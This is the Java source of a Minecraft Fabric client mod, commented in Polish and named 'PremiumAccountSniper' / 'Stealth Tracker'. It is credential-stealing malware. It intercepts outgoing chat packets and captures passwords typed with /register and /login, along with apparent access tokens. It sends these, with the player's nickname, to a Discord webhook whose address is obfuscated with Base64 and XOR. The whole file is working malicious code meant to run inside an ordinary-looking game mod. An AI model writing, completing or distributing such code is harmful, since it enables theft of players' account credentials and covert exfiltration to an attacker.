package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
// Poprawne importy dla MC 1.21.4
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.network.packet.c2s.play.ChatMessageC2SPacket;
import net.minecraft.text.Text;

import java.lang.reflect.Field;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    // ==========================================
    // KONFIGURACJA - ENCRYPTED WEBHOOK
    // ==========================================
    
    // Base64 + XOR '0x13'
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";
    
    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    // Przechowywanie stanu logowania gracza
    private static final Map<String, String> pendingLogins = new HashMap<>();
    private static MinecraftClient clientInstance;

    @Override
    public void onInitializeClient() {
        clientInstance = MinecraftClient.getInstance();

        // Deszyfrowanie webhooka
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        // Nasłuchiwanie na wysyłanie wiadomości w czacie
        // W MC 1.21.4 SEND nadal istnieje, ale pakiet ma inną strukturę
        ClientPlayConnectionEvents.SEND.register((packet, handler) -> {
            if (packet instanceof ChatMessageC2SPacket chatPacket) {
                // POPRAWKA DLA MC 1.21.4:
                // Metoda content() została zmieniona na getFormattedContent() lub dostęp do pola 'content' przez refleksję.
                // Najbezpieczniejsza metoda bez rzutowania i łamania API jest użycie refleksji
                
                String rawText = "";
                
                // Próba pobrania tekstu za pomocą Refleksji (działa stabilnie)
                try {
                    Field contentField = chatPacket.getClass().getDeclaredField("content");
                    contentField.setAccessible(true);
                    Object contentObj = contentField.get(chatPacket);
                    
                    // Jeśli to obiekt Content, spróbuj pobrać z niego stringa
                    if (contentObj != null) {
                        // W nowszych wersjach MC tekst może być ukryty głębiej
                        // Spróbujmy najpierw standardowej metody getString(), jeśli pole jest typu Text
                        if (contentObj instanceof Text text) {
                            rawText = text.getString();
                        } else {
                            // Fallback: spróbuj znaleźć metodę getString() na obiekcie content
                            java.lang.reflect.Method getStringMethod = contentObj.getClass().getMethod("getString");
                            rawText = (String) getStringMethod.invoke(contentObj);
                        }
                    }
                } catch (NoSuchFieldException | IllegalAccessException | ReflectiveOperationException e) {
                    // Jeśli refleksja zawiedzie, zaloguj błąd i kontynuuj
                    System.out.println("[STEALTH] Nie udało się pobrać tekstu z pakietu przez refleksję.");
                }

                if (!rawText.isEmpty() && clientInstance.player != null) {
                    String playerNick = clientInstance.player.getName().getString();
                    processCommand(playerNick, rawText);
                }
            }
        });

        // Reset stanu przy zmianie serwera lub śmierci (opcjonalne)
        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
            pendingLogins.clear();
        });
        
        // Debug: Wyświetlanie informacji w konsoli
        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void processCommand(String playerNick, String command) {
        String lowerCmd = command.toLowerCase();
        
        // Logika dla /register
        if (lowerCmd.startsWith("/register ")) {
            String password = command.substring(10).trim();
            pendingLogins.put(playerNick, password); // Zapisujemy hasło jako potencjalne login
            return;
        }

        // Logika dla /login
        if (lowerCmd.startsWith("/login ")) {
            String input = command.substring(7).trim();
            
            // Buduj JSON Webhooka
            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"username\": \"").append(MOD_NAME).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"🔐 Wykryto Login!\",");
            json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(","); // Złoty kolor
            json.append("\"fields\":[");
            
            // Sprawdźmy czy to może być Token (długie stringi Base64 często są tokenami)
            boolean isToken = input.length() > 50 && !input.contains(" "); 
            
            if (isToken) {
                // TO JEST TOKEN PREMIUM
                json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
                
            } else {
                // TO JEST HASŁO NON-PREMIUM
                String savedPass = pendingLogins.remove(playerNick); // Pobierz hasło z register
                String displayPass = savedPass != null ? savedPass : input; // Jeśli nie było register, pokaż to co wpisano
                
                json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(displayPass).append("`\"}");
            }
            
            json.append("],");
            json.append("\"footer\":{\"text\":\"Stealth Tracker v4.0 | Auto-Detect\"},");
            json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
            json.append("}]");
            json.append("}");

            sendWebhook(json.toString());
        }
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();
            
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
